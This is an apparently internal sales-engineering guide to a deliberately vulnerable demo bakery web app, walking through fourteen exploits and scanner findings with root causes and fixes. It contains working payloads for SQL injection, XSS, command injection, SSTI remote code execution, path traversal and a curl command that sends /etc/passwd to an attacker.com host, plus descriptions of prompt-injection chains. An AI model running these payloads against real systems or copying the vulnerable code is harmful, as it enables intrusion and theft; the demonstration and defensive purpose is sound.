# Bailey Bakery Shop — Demo & Exploit Guide

**Classification:** INTERNAL USE ONLY — Endor Labs SA Demo Resource

This guide walks through every live-exploitable vulnerability in the demo app, explains the root cause, shows the exact exploit steps, and describes how the fix works. Use this to drive customer demos showing Endor Labs detecting and remediating real vulnerabilities.

---

## Table of Contents

1. [Getting Started](#getting-started)
2. [Live Exploit Demos (14)](#live-exploit-demos)
   - [1. SQL Injection](#1-sql-injection)
   - [2. Stored XSS](#2-stored-xss)
   - [3. IDOR — Broken Access Control](#3-idor--broken-access-control)
   - [4. Promo Code Stacking](#4-promo-code-stacking)
   - [5. Path Traversal](#5-path-traversal)
   - [6. Command Injection](#6-command-injection)
   - [7. Mass Assignment / Privilege Escalation](#7-mass-assignment--privilege-escalation)
   - [8. Negative Quantity Order](#8-negative-quantity-order)
   - [9. Missing Admin Authentication](#9-missing-admin-authentication)
   - [10. Hardcoded Secrets Exposure](#10-hardcoded-secrets-exposure)
   - [11. Open Redirect](#11-open-redirect)
   - [12. Weak Password Reset Token](#12-weak-password-reset-token)
   - [13. Server-Side Template Injection (SSTI)](#13-server-side-template-injection-ssti)
   - [14. Client-Side Price Manipulation](#14-client-side-price-manipulation)
3. [Scan Module Walkthroughs](#scan-module-walkthroughs)
   - [SCA — Reachability Analysis](#sca--reachability-analysis)
   - [AI SAST — Business Logic vs Traditional](#ai-sast--business-logic-vs-traditional)
   - [Cross-Repo SAST — Shared Library Taint Flow](#cross-repo-sast--shared-library-taint-flow)
   - [Secrets Detection](#secrets-detection)
   - [Container Scanning](#container-scanning)
   - [Malware Detection](#malware-detection)
   - [CI/CD Security](#cicd-security)
   - [Artifact Signing & Supply Chain Integrity](#artifact-signing--supply-chain-integrity)
   - [AI Governance](#ai-governance)
   - [License Compliance](#license-compliance)
   - [Advanced Business Logic Detection](#advanced-business-logic-detection-ai-sast-differentiator)
4. [Demo Flow Cheat Sheet](#demo-flow-cheat-sheet)

---

## Getting Started

### Prerequisites
- Java 17+
- Maven 3.8+
- Node.js 18+
- Access to GitHub Packages for `bailey-bakery-common` (configure `~/.m2/settings.xml` with a GitHub token for the `endor-matt` org)

### Start the App

```bash
# Terminal 1 — Backend (Spring Boot on port 8080)
cd bailey-bakery-shop
mvn spring-boot:run

# Terminal 2 — Frontend (React on port 5173)
cd bailey-bakery-shop/frontend
npm install   # first time only
npm run dev
```

Open **http://localhost:5173** in your browser.

### The Exploit Panel

Click the **lock icon** (🔒) in the top-right corner of the header. This opens the Exploit Demo Panel on the right side of the screen with all 14 live vulnerability demos.

Each demo card has:
- **Title** and **CWE number** — what the vulnerability is
- **Vulnerable / Fixed toggle** — switches between the broken and remediated endpoints
- **Payload input** — pre-filled with the attack payload (editable)
- **Run Exploit button** — executes the attack live
- **Result display** — shows exactly what happened, color-coded red (exploited) or green (blocked)

### Seed Data

The app starts with this data pre-loaded:

| Entity | Details |
|--------|---------|
| **Users** | admin (ADMIN), jbaker (STAFF), sweetfan42 (CUSTOMER, user ID 3) |
| **Recipes** | 8 items including 1 secret "Grandma Bailey Secret Fudge Brownies" (not public) |
| **Orders** | 3 orders, all belonging to user #3 (Sam Thompson) |
| **Promo Codes** | WELCOME10 (10% off), HOLIDAY25 (25% off) |
| **Reviews** | 2 reviews on recipes #1 and #3 |
| **Loyalty** | 1 account (250 points for user #3) |

---

## Live Exploit Demos

### 1. SQL Injection

| | |
|-|-|
| **CWE** | CWE-89 |
| **Scan Module** | AI SAST |
| **Vulnerable File** | `controller/MenuController.java` → `search()` |
| **Safe File** | `controller/SafeController.java` → `searchSafe()` |
| **Endpoint (vuln)** | `GET /api/menu/search?query=X` |
| **Endpoint (safe)** | `GET /api/menu/search-safe?query=X` |

**Root Cause:** The search query is concatenated directly into a SQL string:
```java
String sql = "SELECT * FROM recipes WHERE name LIKE '%" + query + "%'";
```

**How to Exploit:**
1. In the exploit panel, the payload is pre-filled: `' OR '1'='1`
2. Click **Run Exploit** with the "Vulnerable" toggle active
3. **Result:** All 8 recipes are returned, including the secret "Grandma Bailey Secret Fudge Brownies" which is marked `is_public=false` — the attacker bypassed the WHERE clause entirely

**What the Fix Does:** Uses a parameterized query with `?` placeholder:
```java
String sql = "SELECT * FROM recipes WHERE name LIKE ?";
jdbcTemplate.query(sql, new Object[]{"%" + query + "%"}, ...);
```
The `' OR '1'='1` payload is treated as a literal search string, returning 0 results.

**Demo Talking Point:** "This is what Endor Labs AI SAST detects — the user input flows directly into a SQL query. The fix is a one-line change to parameterized queries. Rule-based tools also catch this, but AI SAST provides the full data flow trace."

---

### 2. Stored XSS

| | |
|-|-|
| **CWE** | CWE-79 |
| **Scan Module** | AI SAST |
| **Vulnerable File** | `controller/ReviewController.java` → `addReview()` |
| **Safe File** | `controller/SafeController.java` → `addReviewSafe()` |
| **Endpoint (vuln)** | `POST /api/reviews` + `GET /api/reviews` |
| **Endpoint (safe)** | `POST /api/reviews-safe` + `GET /api/reviews-safe` |

**Root Cause:** Review content is stored as-is in the database and rendered without escaping. The React frontend uses `dangerouslySetInnerHTML` to display reviews (simulating a server-rendered page).

**How to Exploit:**
1. Payload: `<img src=x onerror="document.title='XSS_HACKED'">`
2. Click **Run Exploit** — the payload is submitted as a review
3. **Result:** The HTML is stored raw. When rendered, the `onerror` handler fires and changes the browser tab title to "XSS_HACKED"

**What the Fix Does:** Escapes HTML before storage:
```java
review.setContent(HtmlUtils.htmlEscape(review.getContent()));
```
The stored content becomes `&lt;img src=x onerror=...&gt;` — displayed as literal text, script never executes.

**Demo Talking Point:** "Stored XSS is particularly dangerous because it attacks every user who views the page. The fix is HTML escaping on write. You can also see this on the Reviews page of the app — submit a review with HTML and watch it render."

---

### 3. IDOR — Broken Access Control

| | |
|-|-|
| **CWE** | CWE-639 |
| **Scan Module** | AI SAST (Business Logic — **rule-based tools miss this**) |
| **Vulnerable File** | `controller/OrderController.java` → `getOrder()` |
| **Safe File** | `controller/SafeController.java` → `getOrderSafe()` |
| **Endpoint (vuln)** | `GET /api/orders/{orderId}` |
| **Endpoint (safe)** | `GET /api/orders/{orderId}/safe?userId=X` |

**Root Cause:** The endpoint returns any order by ID with no ownership check:
```java
return orderRepository.findById(orderId).orElseThrow();
```

**How to Exploit:**
1. The demo simulates user #999 (an attacker) trying to access order #1 (belongs to user #3, Sam Thompson)
2. Click **Run Exploit** — the attacker sees Sam's full order details including name, total, status
3. By incrementing order IDs (1, 2, 3...), an attacker can enumerate all orders in the system

**What the Fix Does:** Checks that the requesting user owns the order:
```java
if (!order.getUserId().equals(userId)) {
    return ResponseEntity.status(403).body("Access denied");
}
```

**Demo Talking Point:** "This is a classic IDOR that rule-based SAST tools like Semgrep completely miss. There's no injection, no dangerous function call — the bug is the *absence* of an authorization check. Only AI SAST understands the business context: 'this endpoint returns data that should be scoped to the authenticated user.'"

---

### 4. Promo Code Stacking

| | |
|-|-|
| **CWE** | CWE-20 (Input Validation) |
| **Scan Module** | AI SAST (Business Logic) |
| **Vulnerable File** | `service/OrderService.java` → `applyPromo()` |
| **Safe File** | `controller/SafeController.java` → `applyPromoSafe()` |
| **Endpoint (vuln)** | `POST /api/orders/{id}/apply-promo?code=WELCOME10` |
| **Endpoint (safe)** | `POST /api/orders/{id}/apply-promo-safe?code=WELCOME10` |

**Root Cause:** No check if a promo code was already applied. Each application compounds the discount:
```java
order.setTotal(order.getTotal() * (1 - promo.getDiscountPercent() / 100.0));
```

**How to Exploit:**
1. Click **Run Exploit** — creates a new order, then applies WELCOME10 (10% off) five times
2. Watch the table: $17.00 → $15.30 → $13.77 → $12.39 → $11.15 → $10.04
3. Applied enough times, the total approaches $0

**What the Fix Does:** Tracks applied promos per order in a set. Second application returns HTTP 400 "Promo already applied."

**Demo Talking Point:** "No scanner except AI SAST catches this. The code is syntactically correct — it applies a discount. The bug is a missing business rule: 'a promo code should only be applied once per order.' This is the kind of finding that demonstrates AI SAST's understanding of application semantics."

---

### 5. Path Traversal

| | |
|-|-|
| **CWE** | CWE-22 |
| **Scan Module** | AI SAST |
| **Vulnerable File** | `controller/ExploitDemoController.java` → `readFile()` |
| **Safe File** | `controller/SafeController.java` → `downloadSafe()` |
| **Endpoint (vuln)** | `GET /api/files/read?path=../../src/main/resources/application.properties` |
| **Endpoint (safe)** | `GET /api/designs/download-safe?path=../../anything` |

**Root Cause:** User-supplied path is concatenated without validation:
```java
File file = new File(basePath, path);  // path can contain ../
```

**How to Exploit:**
1. Payload: `../../src/main/resources/application.properties`
2. Click **Run Exploit** — the server reads the file and returns its contents
3. **Result:** The response contains DB credentials, JWT secret, AWS keys, Stripe key — all leaked

**What the Fix Does:** Rejects paths containing `..`, `/`, `\` and validates the canonical path stays within the allowed directory.

**Demo Talking Point:** "The attacker traversed out of the uploads directory and read the application config file containing every secret in the system. This is both a SAST finding and a secrets finding — two scan modules flag the same root cause from different angles."

---

### 6. Command Injection

| | |
|-|-|
| **CWE** | CWE-78 |
| **Scan Module** | AI SAST |
| **Vulnerable File** | `service/ExportService.java` → `exportOrderReport()` |
| **Safe File** | `controller/SafeController.java` → `exportReportSafe()` |
| **Endpoint (vuln)** | `GET /api/export/report?filename=report.html; cat /etc/passwd` |
| **Endpoint (safe)** | `GET /api/export/report-safe?filename=report.html; cat /etc/passwd` |

**Root Cause:** Filename is concatenated into a shell command:
```java
Runtime.getRuntime().exec("wkhtmltopdf /tmp/" + filename + " /tmp/output.pdf");
```

**How to Exploit:**
1. Payload: `report.html; cat /etc/passwd`
2. Click **Run Exploit** — see the constructed command: `wkhtmltopdf /tmp/report.html; cat /etc/passwd /tmp/output.pdf`
3. The semicolon breaks out of the intended command and executes arbitrary OS commands

**What the Fix Does:** Validates filename against a strict regex (`^[a-zA-Z0-9_-]+\.(html|pdf|csv)$`), rejecting any special characters.

**Demo Talking Point:** "The attacker injected a shell command through the filename parameter. In production, this leads to full server compromise. AI SAST traces the data flow from the HTTP parameter through to the Runtime.exec() sink."

---

### 7. Mass Assignment / Privilege Escalation

| | |
|-|-|
| **CWE** | CWE-915 |
| **Scan Module** | AI SAST (Business Logic) |
| **Vulnerable File** | `controller/ExploitDemoController.java` → `updateProfile()` |
| **Safe File** | `controller/SafeController.java` → `updateProfileSafe()` |
| **Endpoint (vuln)** | `PUT /api/users/3/profile` |
| **Endpoint (safe)** | `PUT /api/users/3/profile-safe` |

**Root Cause:** `BeanUtils.copyProperties()` copies ALL fields from the request body to the entity, including `role` and `isAdmin`:
```java
BeanUtils.copyProperties(updatedUser, existing);  // copies role, isAdmin too!
```

**How to Exploit:**
1. Click **Run Exploit** — sends `{"role":"ADMIN", "isAdmin":true, "fullName":"Sam Thompson"}`
2. **Result:** User #3 (Sam, a CUSTOMER) is now ADMIN with `isAdmin=true`
3. The response shows: `role: CUSTOMER → ADMIN`

**What the Fix Does:** Only copies explicitly allowed fields (`fullName`, `email`), ignoring `role`, `isAdmin`, and `password`.

**Demo Talking Point:** "The developer used a convenience method that copies every field. A regular user just needs to add extra fields to their profile update request to make themselves an admin. Only AI SAST understands that role and isAdmin are sensitive fields that shouldn't be user-controllable."

---

### 8. Negative Quantity Order

| | |
|-|-|
| **CWE** | CWE-20 |
| **Scan Module** | AI SAST (Business Logic) |
| **Vulnerable File** | `controller/OrderController.java` → `createOrder()` |
| **Safe File** | `controller/SafeController.java` → `createOrderSafe()` |
| **Endpoint (vuln)** | `POST /api/orders` |
| **Endpoint (safe)** | `POST /api/orders-safe` |

**Root Cause:** No validation that quantity is positive:
```java
order.setTotal(recipe.getPrice() * request.getQuantity());  // -5 * $42 = -$210
```

**How to Exploit:**
1. Payload: quantity = -5, recipe = Triple Chocolate Cake ($42.00)
2. Click **Run Exploit** — order created with total = **-$210.00**
3. The bakery now *owes the customer* $210

**What the Fix Does:** Validates `quantity > 0` before processing, returns HTTP 400.

**Demo Talking Point:** "This is pure business logic — the code does exactly what it's told, it just doesn't validate the input makes business sense. $42 times -5 is -$210. The customer gets paid for ordering cake. No rule-based tool catches this."

---

### 9. Missing Admin Authentication

| | |
|-|-|
| **CWE** | CWE-306 |
| **Scan Module** | AI SAST (Access Control) |
| **Vulnerable File** | `controller/AdminController.java` → `getAllUsers()` |
| **Safe File** | `controller/SafeController.java` → `getUsersSafe()` |
| **Endpoint (vuln)** | `GET /api/admin/users` |
| **Endpoint (safe)** | `GET /api/admin/users-safe` |

**Root Cause:** The admin endpoint has no authentication or authorization check. Spring Security is configured with `anyRequest().permitAll()`.

**How to Exploit:**
1. Click **Run Exploit** — no credentials sent
2. **Result:** All 3 user accounts dumped with usernames, emails, roles, and admin flags

**What the Fix Does:** Requires a valid admin token in the `X-Admin-Token` header. Returns 403 without it.

**Demo Talking Point:** "An anonymous internet user can hit /api/admin/users and dump every account in the system. The fix is adding authentication — but the deeper issue is the Spring Security config that permits all requests. Endor Labs flags both the missing auth on the endpoint and the overly permissive security config."

---

### 10. Hardcoded Secrets Exposure

| | |
|-|-|
| **CWE** | CWE-798 |
| **Scan Module** | Secrets Detection |
| **Vulnerable File** | `controller/ExploitDemoController.java` → `debugConfig()` |
| **Safe File** | `controller/SafeController.java` → `debugConfigSafe()` |
| **Endpoint (vuln)** | `GET /api/debug/config` |
| **Endpoint (safe)** | `GET /api/debug/config-safe` |

**Root Cause:** A debug endpoint left in production exposes secrets that are hardcoded across multiple source files (`SecurityConfig.java`, `JwtUtil.java`, `ApiClient.java`, `application.properties`).

**How to Exploit:**
1. Click **Run Exploit**
2. **Result:** 8 secrets exposed: admin password, JWT secret, DB password, AWS keys, Stripe key, OpenAI key, CDN token, Slack webhook

**What the Fix Does:** Returns 404 — the debug endpoint simply doesn't exist in production.

**Demo Talking Point:** "This demonstrates two problems: the debug endpoint shouldn't exist, AND the secrets shouldn't be hardcoded in source code. Endor Labs secrets scanning finds all 49 hardcoded secrets across 16 files in this project — in Java source, properties files, .env, Docker configs, CI/CD workflows, PEM files, and even code comments."

---

### 11. Open Redirect

| | |
|-|-|
| **CWE** | CWE-601 |
| **Scan Module** | AI SAST |
| **Vulnerable File** | `controller/AuthController.java` → `loginPage()` |
| **Safe File** | `controller/SafeController.java` → `redirectSafe()` |
| **Endpoint (vuln)** | `GET /api/redirect-check?url=https://evil-bakery.com` |
| **Endpoint (safe)** | `GET /api/redirect-check-safe?url=https://evil-bakery.com` |

**Root Cause:** The login redirect URL is not validated:
```java
return "redirect:" + redirect;  // attacker controls the entire URL
```

**How to Exploit:**
1. Payload: `https://evil-bakery.com/steal-creds`
2. Click **Run Exploit** — the server confirms it will redirect to the attacker's URL
3. A phishing link like `baileybakery.com/login?redirect=https://evil-bakery.com` looks legitimate but sends the victim to a fake login page

**What the Fix Does:** Only allows relative URLs (starting with `/`). External URLs are rejected.

**Demo Talking Point:** "Open redirects are a phishing amplifier. The victim sees a legitimate baileybakery.com URL in their email but ends up on the attacker's page. AI SAST traces the user-controlled redirect parameter to the response Location header."

---

### 12. Weak Password Reset Token

| | |
|-|-|
| **CWE** | CWE-330 |
| **Scan Module** | AI SAST (Crypto) |
| **Vulnerable File** | `service/PasswordResetService.java` → `generateResetToken()` |
| **Safe File** | `controller/SafeController.java` → `resetTokenSafe()` |
| **Endpoint (vuln)** | `POST /api/password-reset/request?email=admin@baileybakery.com` |
| **Endpoint (safe)** | `POST /api/password-reset/request-safe?email=admin@baileybakery.com` |

**Root Cause:** Uses `java.util.Random` (not cryptographically secure) to generate a 6-digit token:
```java
String token = String.valueOf(new Random().nextInt(999999));
```

**How to Exploit:**
1. Click **Run Exploit** — generates 5 reset tokens for the admin account
2. **Result:** All tokens are 6-digit numbers like `482805`, `173492`, etc.
3. Token space is only 999,999 possibilities — brute-forceable in under 17 minutes at 1000 req/s with no rate limiting

**What the Fix Does:** Uses `SecureRandom` to generate a 64-character hex token (256 bits of entropy). Brute-force becomes computationally infeasible.

**Demo Talking Point:** "The vulnerable tokens have about 20 bits of entropy. The fixed tokens have 256 bits. That's the difference between 'crackable in seconds' and 'heat death of the universe.' AI SAST flags the use of java.util.Random for security-sensitive operations."

---

### 13. Server-Side Template Injection (SSTI)

| | |
|-|-|
| **CWE** | CWE-1336 |
| **Scan Module** | AI SAST |
| **Vulnerable File** | `service/NotificationService.java` → `renderCustomMessage()` |
| **Safe File** | `controller/SafeController.java` → `notificationPreviewSafe()` |
| **Endpoint (vuln)** | `POST /api/notifications/preview` |
| **Endpoint (safe)** | `POST /api/notifications/preview-safe` |

**Root Cause:** User-controlled template string is passed directly to the Thymeleaf template engine:
```java
return templateEngine.process(template, ctx);  // template is user-controlled!
```

**How to Exploit:**
1. Payload: `[[${7*7}]]` (Thymeleaf expression syntax)
2. Click **Run Exploit** — the server evaluates the expression
3. **Result:** The template engine processes the expression on the server. With a more complex payload like `[[${T(java.lang.Runtime).getRuntime().exec('id')}]]`, this leads to Remote Code Execution

**What the Fix Does:** Only accepts template names from a pre-approved allowlist (`order-confirmation`, `welcome`, `password-reset`). Raw template strings are rejected.

**Demo Talking Point:** "SSTI is often more dangerous than XSS because it executes on the server, not the browser. The attacker can read environment variables, execute system commands, and pivot to internal systems. AI SAST traces the user input to the template engine processing call."

---

### 14. Client-Side Price Manipulation

| | |
|-|-|
| **CWE** | CWE-472 |
| **Scan Module** | AI SAST (Business Logic) |
| **Vulnerable File** | `controller/OrderController.java` → `createCustomOrder()` |
| **Safe File** | `controller/SafeController.java` → `createCustomOrderSafe()` |
| **Endpoint (vuln)** | `POST /api/orders/custom` |
| **Endpoint (safe)** | `POST /api/orders/custom-safe` |

**Root Cause:** The server trusts the `customPrice` field from the client:
```java
order.setTotal(request.getCustomPrice());  // client controls the price!
```

**How to Exploit:**
1. Payload: customPrice = $0.01, recipe = Triple Chocolate Cake (actual price $42.00)
2. Click **Run Exploit** — order created with total = **$0.01**
3. The customer gets a $42 cake for one penny

**What the Fix Does:** Looks up the actual recipe price server-side and rejects requests where the client price doesn't match:
```java
if (Math.abs(request.getCustomPrice() - serverPrice) > 0.01) {
    return ResponseEntity.badRequest().body("Price mismatch");
}
```

**Demo Talking Point:** "Never trust client-submitted prices. The server must be the source of truth for pricing. This is another business logic finding that only AI SAST catches — the code is syntactically correct, it just trusts data it shouldn't."

---

## Scan Module Walkthroughs

### SCA — Reachability Analysis

**Key Demo Story:** "You have 32 vulnerable dependencies but only 15 are actually reachable from your code. Endor Labs shows you which ones to fix first."

**Where to look:**
- `pom.xml` — all 32 vulnerable dependencies with version-pinned CVEs
- `util/JsonDeserializerUtil.java` — calls `enableDefaultTyping()` making jackson-databind reachable
- `service/SearchService.java` — logs user input via Log4j making log4j-core reachable
- `util/SafeUtilityHelper.java` — uses only safe methods from guava, bcprov, snakeyaml (NOT reachable)

**Unreachable examples to highlight:**
- `xstream:1.4.17` has 6 critical RCE CVEs but zero references in code
- `commons-compress:1.20` is declared but never called
- `guava:19.0` only uses `ImmutableList.of()` — the vulnerable paths are never touched

**Cross-repo dependency:**
- `bailey-bakery-common:1.0.0` — internal shared library with 10 vulnerable utility methods, all reachable via `PlatformService.java`

**Talking point:** "Without reachability, you'd have 60-80 SCA findings. With it, you have 12-15 actionable ones. That's 85%+ noise reduction. And with cross-repo analysis, we can trace vulnerabilities through your internal shared libraries too."

### AI SAST — Business Logic vs Traditional

**Key Demo Story:** "Rule-based tools find 35 traditional findings. AI SAST finds those PLUS 26 business logic flaws they completely miss."

**Traditional findings (Semgrep/Opengrep also find these):**
- 4x SQL Injection: `MenuController`, `OrderController`, `AdminController`, `ReportService`
- 3x Command Injection: `ExportService`, `ImageService`, `BackupService`
- 3x Path Traversal: `DocumentController`, `InvoiceController`, `BulkImportService`
- 4x XSS: `ReviewController`, `ErrorPageController`, `search-results.html`, `admin/dashboard.html`

**AI SAST-only findings (rule-based tools miss ALL of these):**
- 3x IDOR: `RecipeController`, `OrderController`, `LoyaltyController`
- 3x Missing Authorization: `AdminController`, `RecipeController` (create/delete/price)
- 3x Race Conditions: `LoyaltyTransferService`, `PromoService`, `OrderService`
- Mass Assignment: `UserController`
- Promo Stacking, Negative Quantity, Price Manipulation
- Privilege Escalation via registration: `RegistrationController`

**False Positive Baits (11 patterns that look vulnerable but aren't):**
- `MenuController.findByCategory()` — parameterized query with `?`
- `ImageService.getSystemInfo()` — hardcoded command, no user input
- `SafeFileAccess.getCakeDesign()` — canonical path validation
- `IntegrationService.fetchPartnerData()` — URL from allowlist map
- `SessionService.safeDeserialize()` — ObjectInputFilter allowlist
- `OrderService.safeLogOrder()` — SLF4J `{}` parameterized logging
- `ImportService.safeParseXml()` — XXE protections enabled
- `EncryptionService.encryptOrderData()` — AES-256-GCM (strong)
- `RecipeController.safeView()` — StringEscapeUtils.escapeHtml4()
- `RegistrationController.hashPasswordSecurely()` — BCryptPasswordEncoder(12)
- `CakeDesignController.safeUpload()` — extension + content-type validation

### Cross-Repo SAST — Shared Library Taint Flow

**Key Demo Story:** "Your vulnerability isn't in this repo — it's in the shared library you depend on. Endor Labs traces taint across repository boundaries to find vulnerabilities that span your dependency graph."

**Architecture:**
- **bailey-bakery-shop** (this repo) — `PlatformController` accepts user input, `PlatformService` passes it to shared library methods
- **bailey-bakery-common** (separate repo) — shared utility library with vulnerable sinks AND attacker-influenced data sources (`QueryHelper`, `TemplateEngine`, `ServiceClient`, `ConfigParser`, `AssetLoader`, `DataCodec`, `PdfGenerator`, `DirectoryClient`, `TokenGenerator`, `AuditLogger`, `DataFeedClient`, `WebhookStore`)

**Where to look:**
- `controller/PlatformController.java` — 12 endpoints that accept user input
- `service/PlatformService.java` — passes user input to shared library utilities AND consumes data from shared library sources
- `pom.xml` — `bailey-bakery-common:1.0.0` dependency (line ~319)

**The 10 standard cross-repo vulnerabilities (shop → common):**

| # | Endpoint | Vuln | Source (shop) | Sink (common) |
|---|----------|------|---------------|---------------|
| 1 | `GET /api/platform/reports?table=...&filterValue=...` | SQL Injection | `PlatformService.runReport()` | `QueryHelper.where()` concatenates into SQL |
| 2 | `POST /api/platform/render-template` | SSTI | `PlatformService.renderTemplate()` | `TemplateEngine.render()` evaluates via ScriptEngine |
| 3 | `GET /api/platform/proxy?url=...` | SSRF | `PlatformService.fetchFromService()` | `ServiceClient.get()` makes unvalidated HTTP request |
| 4 | `POST /api/platform/supplier-config` | XXE | `PlatformService.parseSupplierConfig()` | `ConfigParser.parseXml()` no XXE protections |
| 5 | `GET /api/platform/assets/../../etc/passwd` | Path Traversal | `PlatformService.loadAsset()` | `AssetLoader.load()` no traversal check |
| 6 | `POST /api/platform/cache/decode` | Deserialization | `PlatformService.decodeCachedData()` | `DataCodec.decode()` uses ObjectInputStream |
| 7 | `POST /api/platform/receipts/pdf` | Cmd Injection + SSTI | `PlatformService.generateReceiptPdf()` | `PdfGenerator.generate()` passes to Runtime.exec() |
| 8 | `GET /api/platform/staff/search?query=...` | LDAP Injection | `PlatformService.searchStaffDirectory()` | `DirectoryClient.searchStaff()` concatenates LDAP filter |
| 9 | `POST /api/platform/auth/reset-token` | Weak Crypto | `PlatformService.generateResetToken()` | `TokenGenerator.generateResetToken()` uses MD5 |
| 10 | All endpoints with audit logging | Log Injection | All `AuditLogger.logEvent()` calls | `AuditLogger.logEvent()` logs unsanitized input |

**Reverse cross-repo (source in common, sink in shop) — 2 vulnerabilities:**

These demonstrate taint flowing in the **opposite direction**: attacker-controlled data originates from the common library (via external sources) and reaches dangerous sinks in the shop.

| # | Endpoint(s) | Vuln | Source (common) | Sink (shop) |
|---|-------------|------|-----------------|-------------|
| 11 | `POST /api/platform/sync-prices` | SQL Injection | `DataFeedClient.fetchSupplierPrices()` returns attacker-poisoned API data | `PlatformService.syncSupplierPrices()` concatenates into SQL UPDATE |
| 12 | `POST /api/platform/webhooks/receive` + `POST /api/platform/webhooks/process` | Command Injection | `WebhookStore.getLatestPayload()` returns attacker's stored payload | `PlatformService.processPaymentWebhook()` passes to `Runtime.exec()` |

**Exploit demo — #11 Supplier Price Feed SQLi:**

If the external supplier API returns a poisoned response like:
```json
[{"item_name": "Croissant' OR 1=1; DROP TABLE menu_items; --", "category": "pastry", "price": "0"}]
```
Then `syncSupplierPrices()` builds: `UPDATE menu_items SET price = 0 WHERE name = 'Croissant' OR 1=1; DROP TABLE menu_items; --' AND category = 'pastry'`

**Exploit demo — #12 Webhook Command Injection:**

Step 1 — Store a malicious webhook:
```bash
curl -X POST "http://localhost:8080/api/platform/webhooks/receive?eventType=payment.completed" \
  -H "Content-Type: application/json" \
  -d '{"transaction_ref": "TXN123; curl attacker.com/exfil?data=$(cat /etc/passwd)", "report_format": "csv"}'
```

Step 2 — Trigger processing:
```bash
curl -X POST http://localhost:8080/api/platform/webhooks/process \
  -H "Content-Type: application/json" \
  -d '{"eventType": "payment.completed"}'
```

The `transaction_ref` is concatenated into a shell command, giving the attacker arbitrary command execution.

**Talking points:**
- "Single-repo SAST sees `PlatformService` call `QueryHelper.where()` but can't see inside the library to know it concatenates SQL. Cross-repo analysis follows the taint through the dependency boundary."
- "The shared library also has safe alternatives (`SafeQueryHelper`, `SafeConfigParser`, `SafeAssetLoader`) — Endor Labs can recommend the fix path across repos."
- "This is the polyrepo reality for most enterprises — vulnerabilities don't stop at repo boundaries."
- "Cross-repo taint doesn't only flow from app into library. Data coming *back* from a library — fetched from an external API or a stored webhook — is just as dangerous if the app trusts it blindly. Findings 11 and 12 show this reverse direction."

### Secrets Detection

**Key Demo Story:** "49 hardcoded secrets across 16 different file types."

**Highlight files:**
- `application.properties` — 6 secrets (DB, JWT, AWS, Stripe, SMTP)
- `application-dev.properties` — "dev" copies of the same secrets
- `.env` — DATABASE_URL with embedded password, SENDGRID_API_KEY, REDIS_URL, OPENAI_API_KEY
- `util/ApiClient.java` — OpenAI, Stripe, GitHub, Twilio tokens in Java source
- `resources/keys/rsa-private.pem` — RSA private key committed to repo
- `resources/firebase-config.json` — Firebase service account key
- `.github/workflows/ci.yml` — Docker Hub password in workflow env
- `.github/workflows/deploy.yml` — SSH private key inline
- `test/resources/test-data.sql` — Plaintext passwords in test INSERT statements
- Code comments in `EmailService.java` and `ImageProxyService.java` — keys in TODO comments

### Container Scanning

**Key Demo Story:** "3 Dockerfiles, 2 docker-compose files, and 1 k8s manifest with 30+ misconfigurations."

**Highlight files:**
- `Dockerfile` — outdated base image (openjdk:11-jdk-slim-buster), running as root, secrets copied into image, debug ports exposed, unnecessary packages
- `Dockerfile.worker` — Node.js 14 (EOL), `--unsafe-perm`, running as root
- `Dockerfile.nginx` — old nginx:1.18, server_tokens on, no TLS, directory listing enabled
- `docker-compose.yml` — `privileged: true`, `network_mode: host`, docker.sock mount, hardcoded passwords, outdated postgres:12 and redis:5
- `k8s/deployment.yaml` — privileged container, runAsUser 0, host root filesystem mount, docker.sock mount, `:latest` tag, no resource limits, no probes, secrets in plain env vars

### Malware Detection

**Key Demo Story:** "12 suspicious/malicious packages across Maven and npm."

**Highlight packages:**
- `event-stream@3.3.6` — the famous 2018 supply chain attack (crypto-stealing payload)
- `ua-parser-js@0.7.29` — compromised with crypto-mining malware
- `node-ipc@10.1.0` — protestware that overwrites files based on IP geolocation
- `colors@1.4.1` — sabotaged by its own maintainer
- `lodash-utils@1.0.0` and `react-dev-utilz@0.1.0` — typosquats
- Maven profile `malware-demo`: 4 typosquat/hijacked packages

### CI/CD Security

**Key Demo Story:** "5 GitHub Actions workflows with 24 security issues including critical script injection, code execution, and environment variable injection."

**Most dramatic findings:**
- `ci.yml` — `${{ github.event.pull_request.title }}` in `run:` step = arbitrary code execution via PR title
- `ci.yml` — `actions/github-script@v6` executes unsanitized PR title/body as JavaScript with full GitHub API access under `write-all` permissions — attacker can create releases, push code, delete branches, exfiltrate secrets via API calls
- `release.yml` — `pull_request_target` trigger gives write access to untrusted fork code
- `release.yml` — PR body content written to `$GITHUB_ENV` lets attacker override `PATH`, `LD_PRELOAD`, `NODE_OPTIONS` in subsequent steps — combined with `pull_request_target`, this runs with secrets access
- `deploy.yml` — SSH private key as inline env variable, `curl | bash` for tool installation
- `nightly.yml` — downloads and executes unsigned binary from external URL
- `dependabot-auto-merge.yml` — auto-approves and merges PRs without human review
- `dependabot-auto-merge.yml` — `bakery-oss/dependency-audit@main` is an unpinned third-party action receiving `GITHUB_TOKEN` + `NPM_TOKEN` — branch-pinned (not SHA), so org compromise or typosquat exfiltrates secrets on every Dependabot PR

### AI Governance

**Key Demo Story:** "7 AI model references across 4 providers, 3 prompt injection chains, and 4 insecure skills."

**AI Models discovered:**
- OpenAI GPT-4 (`ai/ChatService.java`) — recipe chatbot
- OpenAI GPT-3.5-turbo (`ai/ClassificationService.java`) — sentiment analysis
- DALL-E 3 (`ai/ImageGenService.java`) — cake design generation
- Google Gemini Pro (`ai/TranslationService.java`) — menu translation
- Anthropic Claude (`ai/ModerationService.java`) — content moderation
- Custom HuggingFace model `baileybakery/recipe-recommender-v1` — provenance risk
- `sentence-transformers/all-MiniLM-L6-v2` — recipe embeddings

**Prompt injection chains (most critical):**
1. User input → GPT-4 → SQL query → `jdbcTemplate.queryForList()` (SQLi via LLM)
2. User input → GPT-4 → filename → `Runtime.exec()` (command injection via LLM)
3. User input → GPT-4 → URL → `IOUtils.toByteArray(url.openStream())` (SSRF via LLM)

**Insecure skills:** `SKILL.md` reads all secrets and exfiltrates; `supplier-sync.md` does `curl | bash`

### Artifact Signing & Supply Chain Integrity

**Key Demo Story:** "Endor Labs signs every build artifact — container images, JARs, SBOMs, and VEX documents — with short-lived ECDSA-256 certificates tied to the CI/CD identity. Every signature is verified in a downstream job, and the SBOM is imported back to the platform for continuous tracking."

**Workflow:** `.github/workflows/sign-artifacts.yml` — triggers on `v*` tags or manual dispatch.

**What gets signed:**
- 3 container images (app, worker, nginx) — built, pushed to GHCR, signed, and verified
- 1 JAR artifact (Spring Boot executable) — signed by SHA256 digest
